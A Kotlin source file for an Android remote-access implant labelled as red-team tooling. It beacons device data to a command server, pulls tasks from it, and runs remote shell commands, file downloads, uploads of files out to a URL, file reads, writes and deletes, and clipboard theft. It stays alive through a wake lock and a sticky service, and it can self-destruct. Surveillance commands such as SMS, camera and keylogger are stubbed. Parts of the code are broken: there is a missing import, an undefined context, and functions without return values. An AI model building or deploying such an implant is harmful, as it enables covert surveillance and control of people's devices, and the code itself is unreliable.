package com.ollie.redteam.implant

import android.app.Service
import android.content.Context
import android.content.Intent
import android.os.Build
import android.os.IBinder
import android.os.PowerManager
import androidx.annotation.RequiresApi
import com.ollie.redteam.crypto.CryptoModule
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.flow.asStateFlow
import kotlinx.serialization.Serializable
import kotlinx.serialization.json.Json
import java.util.concurrent.atomic.AtomicBoolean
import java.util.concurrent.atomic.AtomicLong
import java.util.concurrent.ConcurrentHashMap

@Serializable
data class C2Config(
    val serverUrl: String,
    val serverPort: Int,
    val useTls: Boolean = true,
    val callbackInterval: Long = 30000,
    val jitterPercent: Int = 20,
    val killDate: Long = 0,
    val headers: Map<String, String> = emptyMap(),
    val userAgent: String = "Mozilla/5.0 (Linux; Android 10; Pixel 3) AppleWebKit/537.36"
)

@Serializable
data class Beacon(
    val implantId: String,
    val timestamp: Long,
    val systemInfo: SystemInfo,
    val taskResults: List<TaskResult> = emptyList()
)

@Serializable
data class SystemInfo(
    val os: String,
    val osVersion: String,
    val deviceModel: String,
    val manufacturer: String,
    val architecture: String,
    val rootAccess: Boolean,
    val networkInterfaces: List<NetworkInterfaceInfo>,
    val installedApps: List<String>,
    val batteryLevel: Int,
    val isCharging: Boolean
)

@Serializable
data class NetworkInterfaceInfo(
    val name: String,
    val ipAddress: String,
    val macAddress: String,
    val isUp: Boolean
)

@Serializable
data class Task(
    val taskId: String,
    val command: CommandType,
    val arguments: Map<String, String>,
    val timeout: Long = 30000
)

enum class CommandType {
    SHELL, DOWNLOAD, UPLOAD, SCREENSHOT, CONTACTS, SMS, CALL_LOGS,
    LOCATION, MICROPHONE, CAMERA, KEYLOGGER, CLIPBOARD,
    WIFI_SCAN, BLUETOOTH_SCAN, NETWORK_SCAN, PORT_SCAN,
    PROCESS_LIST, FILE_LIST, FILE_READ, FILE_WRITE, FILE_DELETE,
    APK_INSTALL, APK_UNINSTALL, PERMISSION_REQUEST,
    SELF_DESTRUCT, UPDATE_CONFIG, SLEEP, WAKE
}

@Serializable
data class TaskResult(
    val taskId: String,
    val success: Boolean,
    val output: String,
    val error: String?,
    val files: List<String> = emptyList()
)

@Serializable
data class ImplantStatus(
    val connected: Boolean,
    val lastCallback: Long,
    val nextCallback: Long,
    val tasksPending: Int,
    val tasksCompleted: Int,
    val errors: Int
)

class ImplantModule private constructor(context: Context) {
    private val crypto = CryptoModule.getInstance()
    private val config = AtomicReference<C2Config?>(null)
    private val implantId = generateImplantId()
    private val running = AtomicBoolean(false)
    private val callbackJob = AtomicReference<kotlinx.coroutines.Job?>(null)
    private val taskQueue = ConcurrentHashMap<String, Task>()
    private val _status = MutableStateFlow<ImplantStatus>(ImplantStatus(false, 0, 0, 0, 0, 0))
    val status = _status.asStateFlow()
    private var service: Service? = null
    private var wakeLock: PowerManager.WakeLock? = null

    companion object {
        @Volatile private var INSTANCE: ImplantModule? = null
        fun getInstance(context: Context): ImplantModule = INSTANCE ?: synchronized(this) {
            INSTANCE ?: ImplantModule(context.applicationContext).also { INSTANCE = it }
        }
    }

    init {
        System.loadLibrary("implant")
        acquireWakeLock(context)
    }

    private fun acquireWakeLock(context: Context) {
        val pm = context.getSystemService(Context.POWER_SERVICE) as PowerManager
        wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "RedTeamImplant::WakeLock")
        wakeLock?.acquire()
    }

    fun initialize(cfg: C2Config) {
        config.set(cfg)
        if (cfg.killDate > 0 && System.currentTimeMillis() > cfg.killDate) {
            selfDestruct()
            return
        }
    }

    fun start(service: Service) {
        this.service = service
        if (running.getAndSet(true)) return

        callbackJob.set(CoroutineScope(Dispatchers.IO).launch {
            beaconLoop()
        })
    }

    fun stop() {
        callbackJob.getAndSet(null)?.cancel()
        running.set(false)
        wakeLock?.release()
        wakeLock = null
    }

    private fun beaconLoop() {
        while (running.get()) {
            val cfg = config.get() ?: return
            if (cfg.killDate > 0 && System.currentTimeMillis() > cfg.killDate) {
                selfDestruct()
                break
            }

            val beacon = buildBeacon()
            val sent = sendBeacon(beacon)

            _status.value = _status.value.copy(
                connected = sent,
                lastCallback = System.currentTimeMillis(),
                nextCallback = System.currentTimeMillis() + calculateJitter(cfg.callbackInterval, cfg.jitterPercent)
            )

            if (sent) {
                pollTasks()
            }

            val sleepTime = calculateJitter(cfg.callbackInterval, cfg.jitterPercent)
            try {
                Thread.sleep(sleepTime)
            } catch (e: InterruptedException) {
                break
            }
        }
    }

    private fun buildBeacon(): Beacon {
        return Beacon(
            implantId = implantId,
            timestamp = System.currentTimeMillis(),
            systemInfo = collectSystemInfo(),
            taskResults = drainTaskResults()
        )
    }

    private fun collectSystemInfo(): SystemInfo {
        return SystemInfo(
            os = "Android",
            osVersion = Build.VERSION.RELEASE,
            deviceModel = Build.MODEL,
            manufacturer = Build.MANUFACTURER,
            architecture = System.getProperty("os.arch"),
            rootAccess = checkRootAccess(),
            networkInterfaces = collectNetworkInterfaces(),
            installedApps = collectInstalledApps(),
            batteryLevel = getBatteryLevel(),
            isCharging = isCharging()
        )
    }

    private fun checkRootAccess(): Boolean {
        return try {
            Runtime.getRuntime().exec("su -c id").waitFor() == 0
        } catch (e: Exception) {
            false
        }
    }

    private fun collectNetworkInterfaces(): List<NetworkInterfaceInfo> {
        val interfaces = mutableListOf<NetworkInterfaceInfo>()
        try {
            java.net.NetworkInterface.networkInterfaces.asSequence()
                .filter { it.isUp && !it.isLoopback }
                .forEach { ni ->
                    val ip = ni.inetAddresses.asSequence()
                        .filter { it is java.net.Inet4Address }
                        .map { it.hostAddress }
                        .firstOrNull() ?: ""
                    val mac = ni.hardwareAddress?.joinToString(":") ?: ""
                    interfaces.add(NetworkInterfaceInfo(ni.name, ip, mac, ni.isUp))
                }
        } catch (e: Exception) {}
        return interfaces
    }

    private fun collectInstalledApps(): List<String> {
        val apps = mutableListOf<String>()
        try {
            context.packageManager.getInstalledApplications(0)
                .forEach { apps.add(it.packageName) }
        } catch (e: Exception) {}
        return apps
    }

    private fun getBatteryLevel(): Int {
        try {
            val filter = android.content.IntentFilter(Intent.ACTION_BATTERY_CHANGED)
            val battery = context.registerReceiver(null, filter)
            val level = battery?.getIntExtra(android.os.BatteryManager.EXTRA_LEVEL, -1) ?: -1
            val scale = battery?.getIntExtra(android.os.BatteryManager.EXTRA_SCALE, -1) ?: -1
            return if (level >= 0 && scale > 0) (level * 100 / scale) else -1
        } catch (e: Exception) { return -1 }
    }

    private fun isCharging(): Boolean {
        try {
            val filter = android.content.IntentFilter(Intent.ACTION_BATTERY_CHANGED)
            val battery = context.registerReceiver(null, filter)
            val status = battery?.getIntExtra(android.os.BatteryManager.EXTRA_STATUS, -1) ?: -1
            return status == android.os.BatteryManager.BATTERY_STATUS_CHARGING ||
                   status == android.os.BatteryManager.BATTERY_STATUS_FULL
        } catch (e: Exception) { return false }
    }

    private fun sendBeacon(beacon: Beacon): Boolean {
        val cfg = config.get() ?: return false
        val json = Json.encodeToString(beacon)
        val encrypted = crypto.encrypt(json, cfg.serverUrl) // Using server URL as key derivation context

        return try {
            val url = "${if (cfg.useTls) "https" else "http"}://${cfg.serverUrl}:${cfg.serverPort}/beacon"
            val client = io.ktor.client.HttpClient(io.ktor.client.engine.android.Android) {
                install(io.ktor.client.plugins.contentnegotiation.ContentNegotiation) {
                    json()
                }
                install(io.ktor.client.plugins.logging.Logging) {
                    level = io.ktor.client.plugins.logging.LogLevel.NONE
                }
            }
            val response = client.post(url) {
                header("User-Agent", cfg.userAgent)
                cfg.headers.forEach { (k, v) -> header(k, v) }
                contentType(io.ktor.http.ContentType.Application.Json)
                setBody(encrypted)
            }
            response.status == io.ktor.http.HttpStatusCode.OK
        } catch (e: Exception) {
            false
        }
    }

    private fun pollTasks() {
        val cfg = config.get() ?: return
        try {
            val url = "${if (cfg.useTls) "https" else "http"}://${cfg.serverUrl}:${cfg.serverPort}/tasks/${implantId}"
            val client = io.ktor.client.HttpClient(io.ktor.client.engine.android.Android) {
                install(io.ktor.client.plugins.contentnegotiation.ContentNegotiation) { json() }
            }
            val response = client.get<String>(url) {
                header("User-Agent", cfg.userAgent)
                cfg.headers.forEach { (k, v) -> header(k, v) }
            }
            if (response.isNotEmpty()) {
                val decrypted = crypto.decrypt(response, cfg.serverUrl)
                val tasks = Json.decodeFromString<List<Task>>(decrypted)
                tasks.forEach { taskQueue[it.taskId] = it }
                _status.value = _status.value.copy(tasksPending = taskQueue.size)
                executeTasks()
            }
        } catch (e: Exception) {
            _status.value = _status.value.copy(errors = _status.value.errors + 1)
        }
    }

    private fun executeTasks() {
        CoroutineScope(Dispatchers.IO).launch {
            val tasks = taskQueue.values.toList()
            for (task in tasks) {
                if (!running.get()) break
                val result = executeTask(task)
                taskQueue.remove(task.taskId)
                _status.value = _status.value.copy(
                    tasksPending = taskQueue.size,
                    tasksCompleted = _status.value.tasksCompleted + 1
                )
            }
        }
    }

    private fun executeTask(task: Task): TaskResult {
        return when (task.command) {
            CommandType.SHELL -> executeShell(task.arguments["cmd"] ?: "")
            CommandType.DOWNLOAD -> downloadFile(task.arguments["url"] ?: "", task.arguments["path"] ?: "")
            CommandType.UPLOAD -> uploadFile(task.arguments["path"] ?: "", task.arguments["url"] ?: "")
            CommandType.SCREENSHOT -> takeScreenshot()
            CommandType.CONTACTS -> dumpContacts()
            CommandType.SMS -> dumpSms()
            CommandType.CALL_LOGS -> dumpCallLogs()
            CommandType.LOCATION -> getLocation()
            CommandType.MICROPHONE -> recordMicrophone(task.arguments["duration"]?.toLong() ?: 10000)
            CommandType.CAMERA -> takePhoto()
            CommandType.KEYLOGGER -> startKeylogger(task.arguments["duration"]?.toLong() ?: 60000)
            CommandType.CLIPBOARD -> getClipboard()
            CommandType.WIFI_SCAN -> scanWifi()
            CommandType.BLUETOOTH_SCAN -> scanBluetooth()
            CommandType.NETWORK_SCAN -> scanNetwork(task.arguments["cidr"] ?: "192.168.1.0/24")
            CommandType.PORT_SCAN -> scanPorts(task.arguments["target"] ?: "", task.arguments["ports"]?.split(",")?.map { it.toInt() } ?: listOf())
            CommandType.PROCESS_LIST -> listProcesses()
            CommandType.FILE_LIST -> listFiles(task.arguments["path"] ?: "/")
            CommandType.FILE_READ -> readFile(task.arguments["path"] ?: "")
            CommandType.FILE_WRITE -> writeFile(task.arguments["path"] ?: "", task.arguments["content"] ?: "")
            CommandType.FILE_DELETE -> deleteFile(task.arguments["path"] ?: "")
            CommandType.APK_INSTALL -> installApk(task.arguments["path"] ?: "")
            CommandType.APK_UNINSTALL -> uninstallApk(task.arguments["package"] ?: "")
            CommandType.PERMISSION_REQUEST -> requestPermission(task.arguments["permission"] ?: "")
            CommandType.SELF_DESTRUCT -> { selfDestruct(); TaskResult(task.taskId, true, "Self-destruct initiated", null) }
            CommandType.UPDATE_CONFIG -> updateConfig(task.arguments)
            CommandType.SLEEP -> { Thread.sleep(task.arguments["duration"]?.toLong() ?: 60000); TaskResult(task.taskId, true, "Slept", null) }
            CommandType.WAKE -> TaskResult(task.taskId, true, "Woke up", null)
        }
    }

    private fun executeShell(cmd: String): TaskResult {
        return try {
            val process = Runtime.getRuntime().exec(cmd)
            val output = process.inputStream.readBytes().decodeToString()
            val error = process.errorStream.readBytes().decodeToString()
            val exitCode = process.waitFor()
            TaskResult("", exitCode == 0, output, if (error.isNotBlank()) error else null)
        } catch (e: Exception) {
            TaskResult("", false, "", e.message)
        }
    }

    private fun downloadFile(url: String, path: String): TaskResult {
        return try {
            java.net.URL(url).openStream().use { input ->
                java.io.FileOutputStream(path).use { output ->
                    input.copyTo(output)
                }
            }
            TaskResult("", true, "Downloaded to $path", null)
        } catch (e: Exception) {
            TaskResult("", false, "", e.message)
        }
    }

    private fun uploadFile(path: String, url: String): TaskResult {
        return try {
            val file = java.io.File(path)
            val client = io.ktor.client.HttpClient(io.ktor.client.engine.android.Android)
            client.post<Unit>(url) {
                header("X-Implant-ID", implantId)
                setBody(io.ktor.client.request.forms.MultiPartFormDataContent(
                    formData {
                        append("file", file.readBytes(), io.ktor.http.ContentType.Application.OctetStream, file.name)
                        append("implant_id", implantId)
                    }
                ))
            }
            TaskResult("", true, "Uploaded $path", null)
        } catch (e: Exception) {
            TaskResult("", false, "", e.message)
        }
    }

    private fun takeScreenshot(): TaskResult {
        // Requires MEDIA_PROJECTION permission - placeholder
        TaskResult("", false, "", "Requires MediaProjection permission")
    }

    private fun dumpContacts(): TaskResult {
        // Requires READ_CONTACTS permission - placeholder
        TaskResult("", false, "", "Requires READ_CONTACTS permission")
    }

    private fun dumpSms(): TaskResult {
        // Requires READ_SMS permission - placeholder
        TaskResult("", false, "", "Requires READ_SMS permission")
    }

    private fun dumpCallLogs(): TaskResult {
        // Requires READ_CALL_LOG permission - placeholder
        TaskResult("", false, "", "Requires READ_CALL_LOG permission")
    }

    private fun getLocation(): TaskResult {
        // Requires ACCESS_FINE_LOCATION permission - placeholder
        TaskResult("", false, "", "Requires location permission")
    }

    private fun recordMicrophone(duration: Long): TaskResult {
        // Requires RECORD_AUDIO permission - placeholder
        TaskResult("", false, "", "Requires RECORD_AUDIO permission")
    }

    private fun takePhoto(): TaskResult {
        // Requires CAMERA permission - placeholder
        TaskResult("", false, "", "Requires CAMERA permission")
    }

    private fun startKeylogger(duration: Long): TaskResult {
        // Requires accessibility service - placeholder
        TaskResult("", false, "", "Requires accessibility service")
    }

    private fun getClipboard(): TaskResult {
        return try {
            val clipboard = context.getSystemService(Context.CLIPBOARD_SERVICE) as android.content.ClipboardManager
            val text = clipboard.primaryClip?.getItemAt(0)?.text?.toString() ?: ""
            TaskResult("", true, text, null)
        } catch (e: Exception) {
            TaskResult("", false, "", e.message)
        }
    }

    private fun scanWifi(): TaskResult {
        // Requires ACCESS_WIFI_STATE, CHANGE_WIFI_STATE - placeholder
        TaskResult("", false, "", "Requires WiFi permissions")
    }

    private fun scanBluetooth(): TaskResult {
        // Requires BLUETOOTH_SCAN, BLUETOOTH_CONNECT - placeholder
        TaskResult("", false, "", "Requires Bluetooth permissions")
    }

    private fun scanNetwork(cidr: String): TaskResult {
        // Delegate to network module
        TaskResult("", false, "", "Use NetworkModule directly")
    }

    private fun scanPorts(target: String, ports: List<Int>): TaskResult {
        // Delegate to network module
        TaskResult("", false, "", "Use NetworkModule directly")
    }

    private fun listProcesses(): TaskResult {
        return try {
            val output = Runtime.getRuntime().exec("ps -A").inputStream.readBytes().decodeToString()
            TaskResult("", true, output, null)
        } catch (e: Exception) {
            TaskResult("", false, "", e.message)
        }
    }

    private fun listFiles(path: String): TaskResult {
        return try {
            val files = java.io.File(path).listFiles() ?: emptyArray()
            val output = files.joinToString("\n") { "${if (it.isDirectory) "d" else "-"}${it.length()} ${it.name}" }
            TaskResult("", true, output, null)
        } catch (e: Exception) {
            TaskResult("", false, "", e.message)
        }
    }

    private fun readFile(path: String): TaskResult {
        return try {
            val content = java.io.File(path).readText()
            TaskResult("", true, content, null)
        } catch (e: Exception) {
            TaskResult("", false, "", e.message)
        }
    }

    private fun writeFile(path: String, content: String): TaskResult {
        return try {
            java.io.File(path).writeText(content)
            TaskResult("", true, "Written $path", null)
        } catch (e: Exception) {
            TaskResult("", false, "", e.message)
        }
    }

    private fun deleteFile(path: String): TaskResult {
        return try {
            java.io.File(path).delete()
            TaskResult("", true, "Deleted $path", null)
        } catch (e: Exception) {
            TaskResult("", false, "", e.message)
        }
    }

    private fun installApk(path: String): TaskResult {
        // Requires REQUEST_INSTALL_PACKAGES - placeholder
        TaskResult("", false, "", "Requires install packages permission")
    }

    private fun uninstallApk(packageName: String): TaskResult {
        // Requires REQUEST_DELETE_PACKAGES - placeholder
        TaskResult("", false, "", "Requires delete packages permission")
    }

    private fun requestPermission(permission: String): TaskResult {
        // Placeholder - would need activity context
        TaskResult("", false, "", "Requires activity context")
    }

    private fun updateConfig(args: Map<String, String>): TaskResult {
        val cfg = config.get() ?: return TaskResult("", false, "", "Not initialized")
        val newConfig = cfg.copy(
            serverUrl = args["serverUrl"] ?: cfg.serverUrl,
            serverPort = args["serverPort"]?.toInt() ?: cfg.serverPort,
            useTls = args["useTls"]?.toBoolean() ?: cfg.useTls,
            callbackInterval = args["callbackInterval"]?.toLong() ?: cfg.callbackInterval,
            jitterPercent = args["jitterPercent"]?.toInt() ?: cfg.jitterPercent,
            killDate = args["killDate"]?.toLong() ?: cfg.killDate,
            headers = args["headers"]?.let { Json.decodeFromString<Map<String, String>>(it) } ?: cfg.headers,
            userAgent = args["userAgent"] ?: cfg.userAgent
        )
        config.set(newConfig)
        TaskResult("", true, "Config updated", null)
    }

    private fun drainTaskResults(): List<TaskResult> {
        // In a real implementation, this would collect results from executed tasks
        return emptyList()
    }

    private fun selfDestruct() {
        stop()
        try {
            context.deleteDatabase("implant.db")
            context.getSharedPreferences("implant", Context.MODE_PRIVATE).edit().clear().apply()
            val filesDir = context.filesDir
            filesDir.listFiles()?.forEach { it.delete() }
            val cacheDir = context.cacheDir
            cacheDir.listFiles()?.forEach { it.delete() }
        } catch (e: Exception) {}
        android.os.Process.killProcess(android.os.Process.myPid())
    }

    private fun calculateJitter(base: Long, jitterPercent: Int): Long {
        val jitter = base * jitterPercent / 100
        return base + (Math.random() * jitter * 2 - jitter).toLong()
    }

    private fun generateImplantId(): String {
        return "impl_${System.currentTimeMillis()}_${(Math.random() * 1000000).toInt()}"
    }
}

class ImplantService : Service() {
    override fun onBind(intent: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        ImplantModule.getInstance(this).start(this)
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val cfg = intent?.getParcelableExtra<C2Config>("config")
        cfg?.let { ImplantModule.getInstance(this).initialize(it) }
        return START_STICKY
    }

    override fun onDestroy() {
        ImplantModule.getInstance(this).stop()
        super.onDestroy()
    }
}